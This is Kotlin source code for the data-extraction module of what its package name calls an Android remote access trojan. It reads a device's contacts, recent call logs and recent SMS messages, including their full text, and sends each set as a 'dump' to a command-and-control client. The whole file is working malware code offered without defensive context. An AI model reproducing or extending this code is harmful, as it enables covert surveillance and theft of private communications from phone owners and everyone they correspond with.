package com.cyberneurova.rat.extraction

import android.content.Context
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Telephony
import com.cyberneurova.rat.core.C2Client
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONArray
import org.json.JSONObject

object SystemDataExtractor {

    /**
     * Extracts all Contacts from the device.
     */
    fun extractContacts(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                val contactsArray = JSONArray()
                val resolver = context.contentResolver
                val cursor = resolver.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    arrayOf(
                        ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                        ContactsContract.CommonDataKinds.Phone.NUMBER
                    ),
                    null, null, null
                )

                cursor?.use {
                    if (it.moveToFirst()) {
                        do {
                            val name = it.getString(0)
                            val number = it.getString(1)
                            if (!name.isNullOrEmpty() && !number.isNullOrEmpty()) {
                                contactsArray.put(JSONObject().apply {
                                    put("name", name)
                                    put("number", number)
                                })
                            }
                        } while (it.moveToNext())
                    }
                }

                val payload = JSONObject().apply {
                    put("type", "contacts_dump")
                    put("count", contactsArray.length())
                    put("data", contactsArray)
                }
                c2Client.sendData(payload)
            } catch (e: Exception) {
                c2Client.sendData(JSONObject().put("type", "error").put("msg", "Contacts: ${e.message}"))
            }
        }
    }

    /**
     * Extracts recent Call Logs.
     */
    fun extractCallLogs(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                val callsArray = JSONArray()
                val resolver = context.contentResolver
                val cursor = resolver.query(
                    CallLog.Calls.CONTENT_URI,
                    arrayOf(
                        CallLog.Calls.NUMBER,
                        CallLog.Calls.DATE,
                        CallLog.Calls.DURATION,
                        CallLog.Calls.TYPE
                    ),
                    null, null,
                    "${CallLog.Calls.DATE} DESC LIMIT 50" // Last 50 calls
                )

                cursor?.use {
                    if (it.moveToFirst()) {
                        do {
                            val number = it.getString(0)
                            val date = it.getLong(1)
                            val duration = it.getInt(2)
                            val type = it.getInt(3)

                            callsArray.put(JSONObject().apply {
                                put("number", number)
                                put("date", date)
                                put("duration_sec", duration)
                                put("type", when (type) {
                                    CallLog.Calls.INCOMING_TYPE -> "incoming"
                                    CallLog.Calls.OUTGOING_TYPE -> "outgoing"
                                    CallLog.Calls.MISSED_TYPE -> "missed"
                                    else -> "unknown"
                                })
                            })
                        } while (it.moveToNext())
                    }
                }

                val payload = JSONObject().apply {
                    put("type", "call_logs_dump")
                    put("count", callsArray.length())
                    put("data", callsArray)
                }
                c2Client.sendData(payload)
            } catch (e: Exception) {
                c2Client.sendData(JSONObject().put("type", "error").put("msg", "Calls: ${e.message}"))
            }
        }
    }

    /**
     * Extracts SMS Logs.
     */
    fun extractSmsLogs(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                val smsArray = JSONArray()
                val resolver = context.contentResolver
                val cursor = resolver.query(
                    Telephony.Sms.CONTENT_URI,
                    arrayOf(
                        Telephony.Sms.ADDRESS,
                        Telephony.Sms.BODY,
                        Telephony.Sms.DATE
                    ),
                    null, null,
                    "${Telephony.Sms.DATE} DESC LIMIT 50" // Last 50 SMS
                )

                cursor?.use {
                    if (it.moveToFirst()) {
                        do {
                            val address = it.getString(0)
                            val body = it.getString(1)
                            val date = it.getLong(2)

                            smsArray.put(JSONObject().apply {
                                put("address", address)
                                put("body", body)
                                put("date", date)
                            })
                        } while (it.moveToNext())
                    }
                }

                val payload = JSONObject().apply {
                    put("type", "sms_logs_dump")
                    put("count", smsArray.length())
                    put("data", smsArray)
                }
                c2Client.sendData(payload)
            } catch (e: Exception) {
                c2Client.sendData(JSONObject().put("type", "error").put("msg", "SMS: ${e.message}"))
            }
        }
    }
}
